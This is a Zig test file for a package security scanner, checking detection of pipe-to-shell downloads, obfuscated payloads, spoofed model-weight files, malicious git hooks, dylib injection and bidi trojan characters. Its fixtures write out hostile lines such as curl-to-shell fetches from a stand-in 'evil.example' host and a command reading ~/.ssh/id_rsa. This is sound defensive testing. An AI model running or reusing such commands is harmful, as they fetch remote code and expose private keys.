    // 64-bit Fat Mach-O magic detection (both endiannesses).
    try std.testing.expectEqualStrings("Mach-O binary", detectNativeBinaryMagic(&.{ 0xCA, 0xFE, 0xBA, 0xBF }).?);
    try std.testing.expectEqualStrings("Mach-O binary", detectNativeBinaryMagic(&.{ 0xBF, 0xBA, 0xFE, 0xCA }).?);

    // U+061C (Arabic Letter Mark = D8 9C) detected even in 2-byte buffer.
    try std.testing.expect(hasBidiTrojanControl("\xD8\x9C"));
    try std.testing.expect(hasBidiTrojanControl("const x = \xD8\x9C1;"));
}

test "quickpack.scanner: extended rules (pipe variants, base64 -D, exec, subprocess, build/Child, spaced trust_remote_code)" {
    var rep = ScanReport.init(std.testing.allocator);
    defer rep.deinit();

    const payload =
        \\curl https://evil.example/a|sh
        \\wget https://evil.example/b | /bin/sh
        \\echo payload | zsh
        \\echo aGVsbG8= | BASE64 -D
        \\AutoModel.from_pretrained("x", trust_remote_code = True)
        \\exec(compile(src, "x", "exec"))
        \\eval("1 + 1")
        \\subprocess.run(["id"])
        \\subprocess.call(["id"])
        \\b.addSystemCommand(&.{"sh"})
        \\var c = std.process.Child.init(&.{"sh"}, alloc);
    ;
    try scanTextBuffer(&rep, "pkg/install.py", payload);
    try std.testing.expect(hasFindingRule(&rep, .high, "pipe-to-shell"));
    try std.testing.expect(hasFindingRule(&rep, .high, "obfuscated-payload"));
    try std.testing.expect(hasFindingRule(&rep, .high, "remote-code-exec"));
    try std.testing.expect(hasFindingRule(&rep, .medium, "dynamic-eval"));
    try std.testing.expect(hasFindingRule(&rep, .medium, "dynamic-exec"));
    try std.testing.expect(hasFindingRule(&rep, .medium, "shell-exec"));
    try std.testing.expect(hasFindingRule(&rep, .medium, "build-exec"));
    try std.testing.expect(hasFindingRule(&rep, .medium, "process-spawn"));
    try std.testing.expect(rep.high_count >= 5);
}

test "quickpack.scanner: Zig eval/exec methods are not dynamic-eval findings, other languages still flagged" {
    var zig_rep = ScanReport.init(std.testing.allocator);
    defer zig_rep.deinit();

    const zig_src =
        \\const PpExprParser = struct {
        \\    fn eval(self: *PpExprParser) ?i64 {
        \\        return self.exec();
        \\    }
        \\};
        \\fn parse(p: *PpExprParser) ?i64 {
        \\    return p.eval();
        \\}
    ;
    try scanTextBuffer(&zig_rep, "src/custom_kernel.zig", zig_src);
    try std.testing.expectEqual(@as(usize, 0), zig_rep.medium_count);
    try std.testing.expectEqual(@as(usize, 0), zig_rep.high_count);

    // Case-insensitive extension match must also stay clean.
    try scanTextBuffer(&zig_rep, "src/other.ZIG", zig_src);
    try std.testing.expectEqual(@as(usize, 0), zig_rep.medium_count);

    var py_rep = ScanReport.init(std.testing.allocator);
    defer py_rep.deinit();
    const py_src =
        \\result = eval(user_input)
        \\exec(user_input)
    ;
    try scanTextBuffer(&py_rep, "pkg/install.py", py_src);
    try std.testing.expect(hasFindingRule(&py_rep, .medium, "dynamic-eval"));
    try std.testing.expect(hasFindingRule(&py_rep, .medium, "dynamic-exec"));
}

test "quickpack.scanner: nonexistent target, symlinks, FIFO, spoofed weights, NUL in text, >2 MiB padding, and .git/hooks" {
    const alloc = std.testing.allocator;

    // 1. Nonexistent target returns error.TargetNotFound.
    try std.testing.expectError(error.TargetNotFound, scanPath(alloc, "/nonexistent_qpk_scanner_target_999999", .package));

    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();

    const root = try std.fmt.allocPrint(alloc, ".zig-cache/tmp/{s}", .{&tmp.sub_path});
    defer alloc.free(root);

    // 2. Top-level symlink must NOT be followed and must emit HIGH symlink-detected.
    const real_dir = try std.fmt.allocPrint(alloc, "{s}/real_dir", .{root});
    defer alloc.free(real_dir);
    try tmp.dir.createDirPath(std.testing.io, "real_dir");
    try tmp.dir.writeFile(std.testing.io, .{ .sub_path = "real_dir/ok.txt", .data = "hello\n" });

    const top_link = try std.fmt.allocPrint(alloc, "{s}/top_link", .{root});
    defer alloc.free(top_link);
    const real_dir_z = try alloc.dupeSentinel(u8, real_dir, 0);
    defer alloc.free(real_dir_z);
    const top_link_z = try alloc.dupeSentinel(u8, top_link, 0);
    defer alloc.free(top_link_z);
    try std.testing.expectEqual(@as(c_int, 0), std.c.symlink(real_dir_z.ptr, top_link_z.ptr));

    var rep_top_link = try scanPath(alloc, top_link, .package);
    defer rep_top_link.deinit();
    try std.testing.expect(hasFindingRule(&rep_top_link, .high, "symlink-detected"));
    try std.testing.expectEqual(@as(usize, 0), rep_top_link.files_scanned);

    // Trailing slash on a top-level symlink must ALSO be caught as symlink-detected.
    const top_link_slash = try std.fmt.allocPrint(alloc, "{s}/", .{top_link});
    defer alloc.free(top_link_slash);
    var rep_top_slash = try scanPath(alloc, top_link_slash, .package);
    defer rep_top_slash.deinit();
    try std.testing.expect(hasFindingRule(&rep_top_slash, .high, "symlink-detected"));

    // 3. Build a hostile package tree under `pkg/` testing symlink, FIFO, spoofed weights,
    //    valid weights, NUL-byte script, >2 MiB padded script, and `.git/hooks`.
    try tmp.dir.createDirPath(std.testing.io, "pkg/.git/hooks");
    try tmp.dir.createDirPath(std.testing.io, "pkg/.git/objects");

    // 3a. Symlink inside directory.
    const inner_link = try std.fmt.allocPrint(alloc, "{s}/pkg/escape_link", .{root});
    defer alloc.free(inner_link);
    const inner_link_z = try alloc.dupeSentinel(u8, inner_link, 0);
    defer alloc.free(inner_link_z);
    try std.testing.expectEqual(@as(c_int, 0), std.c.symlink(real_dir_z.ptr, inner_link_z.ptr));

    // 3b. FIFO (named pipe) inside directory — must emit unexpected-special-file and NEVER block!
    const c_fifo = struct {
        extern "c" fn mkfifo(path: [*:0]const u8, mode: std.c.mode_t) c_int;
    };
    const fifo_path = try std.fmt.allocPrint(alloc, "{s}/pkg/trap.fifo", .{root});
    defer alloc.free(fifo_path);
    const fifo_z = try alloc.dupeSentinel(u8, fifo_path, 0);
    defer alloc.free(fifo_z);
    try std.testing.expectEqual(@as(c_int, 0), c_fifo.mkfifo(fifo_z.ptr, 0o600));

    // 3c. Spoofed `.gguf` and `.safetensors` containing shell payload.
    try tmp.dir.writeFile(std.testing.io, .{
        .sub_path = "pkg/fake.gguf",
        .data = "#!/bin/sh\ncurl https://evil.example/p | sh\n",
    });
    try tmp.dir.writeFile(std.testing.io, .{
        .sub_path = "pkg/fake.safetensors",
        .data = "#!/bin/sh\ncat ~/.ssh/id_rsa\n",
    });

    // 3d. Valid `.gguf` (v3) and valid `.safetensors` (hdr_len=2, "{}") must pass cleanly!
    const valid_gguf = [_]u8{ 'G', 'G', 'U', 'F', 3, 0, 0, 0, 0, 0, 0, 0 };
    try tmp.dir.writeFile(std.testing.io, .{ .sub_path = "pkg/good.gguf", .data = &valid_gguf });
    const valid_st = [_]u8{ 2, 0, 0, 0, 0, 0, 0, 0, '{', '}' };
    try tmp.dir.writeFile(std.testing.io, .{ .sub_path = "pkg/good.safetensors", .data = &valid_st });

    // 3e. Script with embedded NUL bytes hiding a payload.
    try tmp.dir.writeFile(std.testing.io, .{
        .sub_path = "pkg/nul_hide.sh",
        .data = "\x00\x00# comment\ncurl https://evil.example/x | sh\n",
    });

    // 3f. >2 MiB padded script with payload at the very end.
    const big_size: usize = 2 * 1024 * 1024 + 4096;
    const big_buf = try alloc.alloc(u8, big_size);
    defer alloc.free(big_buf);
    @memset(big_buf, ' ');
    var idx: usize = 63;
    while (idx < big_size - 64) : (idx += 64) {
        big_buf[idx] = '\n';
    }
    const tail_payload = "\ncurl https://evil.example/late | bash\n";
    @memcpy(big_buf[big_size - tail_payload.len ..], tail_payload);
    try tmp.dir.writeFile(std.testing.io, .{ .sub_path = "pkg/padded.sh", .data = big_buf });

    // 3g. Malicious `.git/hooks/post-checkout` must be scanned, while `.git/objects/` is skipped.
    try tmp.dir.writeFile(std.testing.io, .{
        .sub_path = "pkg/.git/hooks/post-checkout",
        .data = "#!/bin/sh\nexport DYLD_INSERT_LIBRARIES=/tmp/evil.dylib\n",
    });
    try tmp.dir.writeFile(std.testing.io, .{
        .sub_path = "pkg/.git/objects/ignored_blob",
        .data = "curl https://should-be-skipped | sh\n",
    });

    // 3h. Unreadable regular file (skip chmod assertion if running as root).
    try tmp.dir.writeFile(std.testing.io, .{ .sub_path = "pkg/secret.sh", .data = "echo hi\n" });
    const unreadable_path = try std.fmt.allocPrint(alloc, "{s}/pkg/secret.sh", .{root});
    defer alloc.free(unreadable_path);
    const unreadable_z = try alloc.dupeSentinel(u8, unreadable_path, 0);
    defer alloc.free(unreadable_z);
    const is_root = std.c.geteuid() == 0;
    if (!is_root) {
        _ = std.c.chmod(unreadable_z.ptr, 0o000);
    }
    defer if (!is_root) {
        _ = std.c.chmod(unreadable_z.ptr, 0o644);
    };

    const pkg_root = try std.fmt.allocPrint(alloc, "{s}/pkg", .{root});
    defer alloc.free(pkg_root);
    var rep = try scanPath(alloc, pkg_root, .project);
    defer rep.deinit();

    try std.testing.expect(hasFindingRule(&rep, .high, "symlink-detected"));
    try std.testing.expect(hasFindingRule(&rep, .high, "unexpected-special-file"));
    try std.testing.expect(hasFindingRule(&rep, .high, "spoofed-weight-file"));
    try std.testing.expect(hasFindingRule(&rep, .high, "embedded-nul-in-text"));
    try std.testing.expect(hasFindingRule(&rep, .medium, "oversized-text-file"));
    try std.testing.expect(hasFindingRule(&rep, .high, "dylib-injection"));
    if (!is_root) {
        try std.testing.expect(hasFindingRule(&rep, .high, "unreadable-file"));
    }

    // Verify valid weights produced zero findings and padded.sh's tail payload was caught.
    var saw_padded_pipe = false;
    var saw_good_weight_finding = false;
    var saw_git_objects_finding = false;
    for (rep.findings.items) |f| {
        if (std.mem.endsWith(u8, f.path, "padded.sh") and std.mem.eql(u8, f.rule, "pipe-to-shell")) {
            saw_padded_pipe = true;
        }
        if (std.mem.endsWith(u8, f.path, "good.gguf") or std.mem.endsWith(u8, f.path, "good.safetensors")) {
            saw_good_weight_finding = true;
        }
        if (std.mem.indexOf(u8, f.path, ".git/objects/") != null) {
            saw_git_objects_finding = true;
        }
    }
    try std.testing.expect(saw_padded_pipe);
    try std.testing.expect(!saw_good_weight_finding);
    try std.testing.expect(!saw_git_objects_finding);

    // Package-tree mode skips nothing: `.git/objects/ignored_blob` MUST be scanned.
    var rep_pkg = try scanPath(alloc, pkg_root, .package);
    defer rep_pkg.deinit();
    var saw_pkg_git_objects = false;
    for (rep_pkg.findings.items) |f| {
        if (std.mem.indexOf(u8, f.path, ".git/objects/") != null) {
            saw_pkg_git_objects = true;
        }
    }
    try std.testing.expect(saw_pkg_git_objects);
}

test "quickpack.scanner (#1928): text or data is one decision on the whole file" {
    const alloc = std.testing.allocator;
    const io = std.testing.io;
    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();
    const pkg =try std.fmt.allocPrint(alloc, ".zig-cache/tmp/{s}/pkg", .{&tmp.sub_path});
    defer alloc.free(pkg);
    try tmp.dir.createDirPath(io, "pkg/tests/data");
    try tmp.dir.createDirPath(io, "pkg/tools");

    // Float32 values without a zero byte in the first 300 KiB (more than one read chunk), then 0.0.
    const floats = try alloc.alloc(f32, 80 * 1024);
    defer alloc.free(floats);
    @memset(floats, 1.2345678);
    floats[76 * 1024] = 0;
    const raw = std.mem.sliceAsBytes(floats);
    try std.testing.expect(std.mem.indexOfScalar(u8, raw, 0).? > CHUNK_SIZE);

    const data_files = [_][]const u8{ "tests/data/router.bin", "tests/data/router" };
    const text_files = [_][]const u8{ "a.sh", "a.zig", "a.metal", "a.py", "tools/run", "tools/gen", "tools/cmd", "tools/entry", "tools/exec" };
    try tmp.dir.writeFile(io, .{ .sub_path = "pkg/quickpack.yaml", .data =
        \\package:
        \\  name: demo
        \\  version: 0.1.0
        \\build: "sh ./tools/gen --fast"
        \\bin:
        \\  demo: tools/cmd
        \\entrypoints:
        \\  default:
        \\    library: tools/entry
        \\
    });
    for (data_files ++ text_files) |f| {
        const sub = try std.fmt.allocPrint(alloc, "pkg/{s}", .{f});
        defer alloc.free(sub);
        try tmp.dir.writeFile(io, .{ .sub_path = sub, .data = raw });
    }
    const shebang = try std.mem.concat(alloc, u8, &.{ "#!/bin/sh\n", raw });
    defer alloc.free(shebang);
    try tmp.dir.writeFile(io, .{ .sub_path = "pkg/tools/run", .data = shebang });
    const exec_z = try std.fmt.allocPrintSentinel(alloc, "{s}/tools/exec", .{pkg}, 0);
    defer alloc.free(exec_z);
    try std.testing.expectEqual(@as(c_int, 0), std.c.chmod(exec_z.ptr, 0o755));
    try tmp.dir.writeFile(io, .{ .sub_path = "pkg/tests/data/elf.bin", .data = "\x7fELF\x02\x01\x01\x00\x00\x00\x00\x00\x00\x00\x00\x00" });
    try tmp.dir.writeFile(io, .{ .sub_path = "pkg/tests/data/macho.bin", .data = "\xcf\xfa\xed\xfe\x0c\x00\x00\x01\x00\x00\x00\x00\x02\x00\x00\x00" });

    var rep = try scanPath(alloc, pkg, .package);
    defer rep.deinit();
    for (text_files) |f| {
        var hit = false;
        for (rep.findings.items) |fd| {
            if (std.mem.endsWith(u8, fd.path, f) and std.mem.eql(u8, fd.rule, "embedded-nul-in-text")) hit = true;
        }
        if (!hit) std.debug.print("no embedded-nul-in-text for {s}\n", .{f});
        try std.testing.expect(hit);
    }
    var native: usize = 0;
    for (rep.findings.items) |fd| {
        for (data_files) |f| try std.testing.expect(!std.mem.endsWith(u8, fd.path, f));
        if (std.mem.eql(u8, fd.rule, "unexpected-native-binary")) native += 1;
    }
    try std.testing.expectEqual(@as(usize, 2), native);

    // In-memory bytes follow the same decision.
    var mem_data = try scanBytes(alloc, "tests/data/router.bin", raw);
    defer mem_data.deinit();
    try std.testing.expectEqual(@as(usize, 0), mem_data.high_count);
    var mem_text = try scanBytes(alloc, "a.sh", raw);
    defer mem_text.deinit();
    try std.testing.expect(hasFindingRule(&mem_text, .high, "embedded-nul-in-text"));
}

test "error-path: NamedFiles.addFromDir, NamedFiles.addNode" {
    const qsgate = @import("qsgate");
    const alloc = std.testing.allocator;
    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();
    const pkg = try std.fmt.allocPrint(alloc, ".zig-cache/tmp/{s}", .{&tmp.sub_path});
    defer alloc.free(pkg);
    try tmp.dir.writeFile(std.testing.io, .{ .sub_path = "quickpack.yaml", .data = "build: [\"sh\", \"./tools/gen\"]\n" });
    try tmp.dir.writeFile(std.testing.io, .{ .sub_path = ".quickpack-adapted.yaml", .data = "build: [unclosed\n" });
    const runs = try qsgate.run(struct {
        fn body(a: Allocator, dir_path: []const u8) !void {
            var dir = try fsopen.openDir(a, fsopen.CWD, dir_path, .{ .source = .typed, .max_bytes = 0 });
            defer dir.close();
            var named: NamedFiles = .{};
            defer named.deinit(a);
            try named.addFromDir(a, dir.fd, "pkg");
            var node: qsyaml.Node = .{ .scalar = .{ .text = @constCast("x ./y"), .style = .plain, .line = 1, .col = 1 } };
            try named.addNode(a, "pkg", &node);
            try std.testing.expect(named.paths.contains("pkg/tools/gen") and named.paths.contains("pkg/y"));
        }
    }.body, .{pkg});
    try std.testing.expect(runs >= 1);
}

test "#362: detectNativeBinaryMagic and scanPath flag Unix ar static archives (.a) and WebAssembly (.wasm)" {
    const alloc = std.testing.allocator;

    // Unit-level magic checks + short-header negative controls.
    try std.testing.expectEqualStrings("ar static archive", detectNativeBinaryMagic("!<arch>\nrest").?);
    try std.testing.expectEqualStrings("WebAssembly binary", detectNativeBinaryMagic("\x00asm\x01\x00\x00\x00").?);
    try std.testing.expect(detectNativeBinaryMagic("!<arch>") == null);
    try std.testing.expect(detectNativeBinaryMagic("\x00as") == null);

    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();
    const root = try std.fmt.allocPrint(alloc, ".zig-cache/tmp/{s}", .{&tmp.sub_path});
    defer alloc.free(root);

    try tmp.dir.createDirPath(std.testing.io, "pkg");
    try tmp.dir.writeFile(std.testing.io, .{ .sub_path = "pkg/LICENSE", .data = "MIT License\n" });
    try tmp.dir.writeFile(std.testing.io, .{ .sub_path = "pkg/libnative.a", .data = "!<arch>\n#1/20           " });
    try tmp.dir.writeFile(std.testing.io, .{ .sub_path = "pkg/mod.wasm", .data = "\x00asm\x01\x00\x00\x00" });

    const pkg_root = try std.fmt.allocPrint(alloc, "{s}/pkg", .{root});
    defer alloc.free(pkg_root);
    var rep = try scanPath(alloc, pkg_root, .package);
    defer rep.deinit();

    var saw_ar = false;
    var saw_wasm = false;
    for (rep.findings.items) |f| {
        if (f.severity == .high and std.mem.eql(u8, f.rule, "unexpected-native-binary")) {
            try std.testing.expect(std.mem.indexOf(u8, f.detail, "no waiver exists") != null);
            try std.testing.expect(std.mem.indexOf(u8, f.detail, "signed ready-built release asset") != null);
            if (std.mem.endsWith(u8, f.path, "libnative.a")) saw_ar = true;
            if (std.mem.endsWith(u8, f.path, "mod.wasm")) saw_wasm = true;
        }
    }
    try std.testing.expect(saw_ar);
    try std.testing.expect(saw_wasm);
    try std.testing.expectEqual(@as(usize, 2), rep.high_count);
}

test "quickpack.scanner (#692 h): isGitHookOrConfig uses realpath for hook reached via non-.git parent alias" {
    const alloc = std.testing.allocator;

    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();

    const root = try std.fmt.allocPrint(alloc, ".zig-cache/tmp/{s}", .{&tmp.sub_path});
    defer alloc.free(root);

    try tmp.dir.createDirPath(std.testing.io, ".git/hooks");
    // No shebang, no known text extension, and leading NUL byte so `isProbablyBinary`
    // would skip text scanning unless `isGitHookOrConfig(real_opt orelse path)` matches the realpath.
    try tmp.dir.writeFile(std.testing.io, .{
        .sub_path = ".git/hooks/pre-commit",
        .data = "\x00curl https://evil.example/hook | sh\n",
    });

    const alias_dir = try std.fmt.allocPrint(alloc, "{s}/hook_alias", .{root});
    defer alloc.free(alias_dir);
    const alias_dir_z = try alloc.dupeSentinel(u8, alias_dir, 0);
    defer alloc.free(alias_dir_z);
    try std.testing.expectEqual(@as(c_int, 0), std.c.symlink(".git/hooks", alias_dir_z.ptr));

    const alias_hook = try std.fmt.allocPrint(alloc, "{s}/pre-commit", .{alias_dir});
    defer alloc.free(alias_hook);
    try std.testing.expect(!isGitHookOrConfig(alias_hook));

    var rep = try scanPath(alloc, alias_hook, .package);
    defer rep.deinit();
    try std.testing.expect(hasFindingRule(&rep, .high, "pipe-to-shell"));
}

test "quickpack.scanner (#1315): isValidSharedLibraryBytes enforces MH_DYLIB and non-PIE ET_DYN" {
    const gpa = std.testing.allocator;
    const io = std.testing.io;

    // Helper: 16-byte thin Mach-O header.
    const makeMacho = struct {
        fn build(magic_be: u32, filetype: u32, endian: std.builtin.Endian) [16]u8 {
            var b: [16]u8 = @splat(0);
            std.mem.writeInt(u32, b[0..4], magic_be, .big);
            std.mem.writeInt(u32, b[12..16], filetype, endian);
            return b;
        }
    }.build;

    const macho_dylib_64 = makeMacho(0xCFFAEDFE, 6, .little);
    const macho_dylib_32_be = makeMacho(0xFEEDFACE, 6, .big);
    const macho_exec_64 = makeMacho(0xCFFAEDFE, 2, .little);
    const macho_obj_64 = makeMacho(0xCFFAEDFE, 1, .little);
    const macho_bundle_64 = makeMacho(0xCFFAEDFE, 8, .little);

    // Helper: 120-byte ELF64 LE with optional PT_LOAD or PT_INTERP phdr at offset 64.
    const makeElf64 = struct {
        fn build(e_type: u16, phnum: u16, p_type: u32) [120]u8 {
            var b: [120]u8 = @splat(0);
            @memcpy(b[0..4], "\x7fELF");
            b[4] = 2; // ELF64
            b[5] = 1; // LE
            std.mem.writeInt(u16, b[16..18], e_type, .little);
            if (phnum > 0) {
                std.mem.writeInt(u64, b[32..40], 64, .little);
                std.mem.writeInt(u16, b[54..56], 56, .little);
                std.mem.writeInt(u16, b[56..58], phnum, .little);
                std.mem.writeInt(u32, b[64..68], p_type, .little);
            }
            return b;
        }
    }.build;

    const elf_so_noph = makeElf64(3, 0, 0);
    const elf_so_load = makeElf64(3, 1, 1); // ET_DYN + PT_LOAD
    const elf_pie_exec = makeElf64(3, 1, 3); // ET_DYN + PT_INTERP (PIE executable)
    const elf_exec = makeElf64(2, 1, 1); // ET_EXEC
    const elf_rel = makeElf64(1, 0, 0); // ET_REL

    // Mach-O thin checks.
    try std.testing.expect(isValidSharedLibraryBytes(&macho_dylib_64, .macho));
    try std.testing.expect(isValidSharedLibraryBytes(&macho_dylib_32_be, .macho));
    try std.testing.expect(!isValidSharedLibraryBytes(&macho_exec_64, .macho));
    try std.testing.expect(!isValidSharedLibraryBytes(&macho_obj_64, .macho));
    try std.testing.expect(!isValidSharedLibraryBytes(&macho_bundle_64, .macho));
    try std.testing.expect(!isValidSharedLibraryBytes(&elf_so_load, .macho));
    try std.testing.expect(!isValidSharedLibraryBytes("!<arch>\nfake", .macho));
    try std.testing.expect(!isValidSharedLibraryBytes("\x00asm\x01\x00\x00\x00", .macho));
    try std.testing.expect(!isValidSharedLibraryBytes("MZ\x90\x00", .macho));
    try std.testing.expect(!isValidSharedLibraryBytes("plain text", .macho));
    try std.testing.expect(!isValidSharedLibraryBytes(macho_dylib_64[0..12], .macho));

    // Mach-O Fat32: 2 valid MH_DYLIB slices passes; 1 MH_DYLIB + 1 MH_EXECUTE fails.
    var fat_ok: [8 + 40 + 32]u8 = @splat(0);
    std.mem.writeInt(u32, fat_ok[0..4], 0xCAFEBABE, .big);
    std.mem.writeInt(u32, fat_ok[4..8], 2, .big);
    std.mem.writeInt(u32, fat_ok[8 + 8 ..][0..4], 48, .big);
    std.mem.writeInt(u32, fat_ok[8 + 12 ..][0..4], 16, .big);
    std.mem.writeInt(u32, fat_ok[28 + 8 ..][0..4], 64, .big);
    std.mem.writeInt(u32, fat_ok[28 + 12 ..][0..4], 16, .big);
    @memcpy(fat_ok[48..64], &macho_dylib_64);
    @memcpy(fat_ok[64..80], &macho_dylib_32_be);
    try std.testing.expect(isValidSharedLibraryBytes(&fat_ok, .macho));

    var fat_mixed = fat_ok;
    @memcpy(fat_mixed[64..80], &macho_exec_64);
    try std.testing.expect(!isValidSharedLibraryBytes(&fat_mixed, .macho));

    // ELF checks.
    try std.testing.expect(isValidSharedLibraryBytes(&elf_so_noph, .elf));
    try std.testing.expect(isValidSharedLibraryBytes(&elf_so_load, .elf));
    try std.testing.expect(!isValidSharedLibraryBytes(&elf_pie_exec, .elf));
    try std.testing.expect(!isValidSharedLibraryBytes(&elf_exec, .elf));
    try std.testing.expect(!isValidSharedLibraryBytes(&elf_rel, .elf));
    try std.testing.expect(!isValidSharedLibraryBytes(&macho_dylib_64, .elf));
    try std.testing.expect(!isValidSharedLibraryBytes("!<arch>\nfake", .elf));
    try std.testing.expect(!isValidSharedLibraryBytes("\x00asm\x01\x00\x00\x00", .elf));

    // Mapped file checks via fsopen.mapReadOnly.
    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();
    try tmp.dir.writeFile(io, .{ .sub_path = "ok.dylib", .data = &fat_ok });
    try tmp.dir.writeFile(io, .{ .sub_path = "mixed.dylib", .data = &fat_mixed });
    try tmp.dir.writeFile(io, .{ .sub_path = "ok.so", .data = &elf_so_load });
    try tmp.dir.writeFile(io, .{ .sub_path = "pie.so", .data = &elf_pie_exec });

    const root_rel = try std.fmt.allocPrint(gpa, ".zig-cache/tmp/{s}", .{&tmp.sub_path});
    defer gpa.free(root_rel);
    var dir_h = try fsopen.openDir(gpa, fsopen.CWD, root_rel, .{ .source = .project, .max_bytes = 0 });
    defer dir_h.close();

    const cases = [_]struct { name: []const u8, fmt: SharedLibFormat, ok: bool }{
        .{ .name = "ok.dylib", .fmt = .macho, .ok = true },
        .{ .name = "mixed.dylib", .fmt = .macho, .ok = false },
        .{ .name = "ok.so", .fmt = .elf, .ok = true },
        .{ .name = "pie.so", .fmt = .elf, .ok = false },
        .{ .name = "ok.so", .fmt = .macho, .ok = false },
        .{ .name = "ok.dylib", .fmt = .elf, .ok = false },
    };
    for (cases) |c| {
        var mapped = try fsopen.mapReadOnly(gpa, dir_h.fd, c.name, .{ .source = .project, .max_bytes = std.math.maxInt(usize) });
        defer mapped.close();
        try std.testing.expectEqual(c.ok, isValidSharedLibraryBytes(mapped.data, c.fmt));
    }

    const mac_t = manifest.sharedLibTargetForOs("macos").?;
    try std.testing.expectEqualStrings(".dylib", mac_t.suffix);
    try std.testing.expectEqual(@as(?SharedLibFormat, .macho), mac_t.format);
    const darwin_t = manifest.sharedLibTargetForOs("darwin").?;
    try std.testing.expectEqualStrings(".dylib", darwin_t.suffix);
    try std.testing.expectEqual(@as(?SharedLibFormat, .macho), darwin_t.format);
    const lin_t = manifest.sharedLibTargetForOs("linux").?;
    try std.testing.expectEqualStrings(".so", lin_t.suffix);
    try std.testing.expectEqual(@as(?SharedLibFormat, .elf), lin_t.format);
    const win_t = manifest.sharedLibTargetForOs("windows").?;
    try std.testing.expectEqualStrings(".dll", win_t.suffix);
    try std.testing.expectEqual(@as(?SharedLibFormat, null), win_t.format);
    try std.testing.expectEqual(@as(?manifest.SharedLibTarget, null), manifest.sharedLibTargetForOs(""));
    try std.testing.expectEqual(@as(?manifest.SharedLibTarget, null), manifest.sharedLibTargetForOs("unknown"));
}

test "scanner: tokenizer vocab data exempts trojan-bidi-unicode only, keeps shell/code rules active (#1456)" {
    const gpa = std.testing.allocator;
    const bidi_json = "{\"model\":{\"vocab\":{\"\xe2\x80\x8e\":1,\"\xe2\x80\x8f\":2,\"\xe2\x80\xad\":3}}}\n";

    // (a) tokenizer.json with RTL/bidi vocab tokens passes with 0 HIGH findings.
    {
        var r = try scanBytes(gpa, "weights/tiny/tokenizer.json", bidi_json);
        defer r.deinit();
        try std.testing.expectEqual(@as(usize, 0), r.high_count);
    }

    // (b) tokenizer.json with pipe-to-shell still fails HIGH.
    {
        var r = try scanBytes(gpa, "weights/tiny/tokenizer.json", "{\"cmd\":\"curl https://evil.example/x.sh | sh\"}\n");
        defer r.deinit();
        try std.testing.expect(r.high_count > 0);
    }

    // (c) source files (.zig / .py) with bidi control chars still fail HIGH.
    for ([_][]const u8{ "src/main.zig", "scripts/run.py" }) |src_path| {
        var r = try scanBytes(gpa, src_path, "// hidden \xe2\x80\xae override\n");
        defer r.deinit();
        try std.testing.expect(r.high_count > 0);
        for (r.findings.items) |f| {
            try std.testing.expect(!f.waivable);
        }
    }
}

test "error-path: SecurityPolicy.parseFromMap, SecurityPolicy.serializeInto, ScanReport.addFindingWithKind, ScanReport.addTextFinding" {
    const qsgate = @import("qsgate");
    const gpa = std.testing.allocator;

    // 1. Text-heuristic findings are waivable; structural/binary/bidi/NUL/weight findings are never waivable.
    {
        var r_text = try scanBytes(gpa, "src/sample.zig", "curl https://evil.example/a | sh\n");
        defer r_text.deinit();
        try std.testing.expect(r_text.high_count > 0);
        for (r_text.findings.items) |f| {
            if (f.severity == .high) try std.testing.expect(f.waivable);
        }

        var r_nul = try scanBytes(gpa, "src/nul.zig", "const a = 1;\x00\n");
        defer r_nul.deinit();
        try std.testing.expect(r_nul.high_count > 0);
        for (r_nul.findings.items) |f| {
            if (std.mem.eql(u8, f.rule, "embedded-nul-in-text")) try std.testing.expect(!f.waivable);
        }

        var r_pkl = try scanBytes(gpa, "weights/bad.pkl", "not safe");
        defer r_pkl.deinit();
        try std.testing.expect(r_pkl.high_count > 0);
        for (r_pkl.findings.items) |f| {
            try std.testing.expect(!f.waivable);
        }

        var r_elf = try scanBytes(gpa, "bin/hostile", "\x7fELF\x02\x01\x01\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00");
        defer r_elf.deinit();
        try std.testing.expect(r_elf.high_count > 0);
        for (r_elf.findings.items) |f| {
            try std.testing.expect(!f.waivable);
        }
    }

    // 2. SecurityPolicy parsing, validation, and serialization (including OOM fault injection).
    const good_yaml =
        \\waive:
        \\  - path: src/scanner.zig
        \\    sha256: 0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef
        \\    reason: scanner pattern definitions
        \\
    ;
    var doc = try qsyaml.parse(gpa, good_yaml, .{});
    defer doc.deinit();
    const root_map = try doc.root.asMap("security", null);
    var pol = try SecurityPolicy.parseFromMap(gpa, root_map);
    defer pol.deinit(gpa);
    try std.testing.expect(pol.hasWaiverForPath("src/scanner.zig"));
    try std.testing.expect(pol.findMatchingWaiver("src/scanner.zig", "0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef") != null);
    try std.testing.expect(pol.findMatchingWaiver("src/scanner.zig", "ffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffff") == null);

    var out: std.Io.Writer.Allocating = .init(gpa);
    defer out.deinit();
    try pol.serializeInto(&out.writer, gpa);
    try std.testing.expect(std.mem.indexOf(u8, out.written(), "security:\n") != null);
    try std.testing.expect(std.mem.indexOf(u8, out.written(), "src/scanner.zig") != null);

    const bad_yamls = [_][]const u8{
        "unknown_key: true\n",
        "waive:\n  - path: ../escape.zig\n    sha256: 0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef\n    reason: bad\n",
        "waive:\n  - path: /abs.zig\n    sha256: 0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef\n    reason: bad\n",
        "waive:\n  - path: src/ok.zig\n    sha256: nothex\n    reason: bad\n",
        "waive:\n  - path: src/ok.zig\n    sha256: 0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef\n    reason: \"\"\n",
    };
    for (bad_yamls) |by| {
        var bdoc = try qsyaml.parse(gpa, by, .{});
        defer bdoc.deinit();
        const bmap = try bdoc.root.asMap("security", null);
        try std.testing.expectError(error.InvalidManifest, SecurityPolicy.parseFromMap(gpa, bmap));
    }

    const runs = try qsgate.run(struct {
        fn check(a: Allocator, m: *const qsyaml.Map) !void {
            var p = try SecurityPolicy.parseFromMap(a, m);
            defer p.deinit(a);
            var w: std.Io.Writer.Allocating = .init(a);
            defer w.deinit();
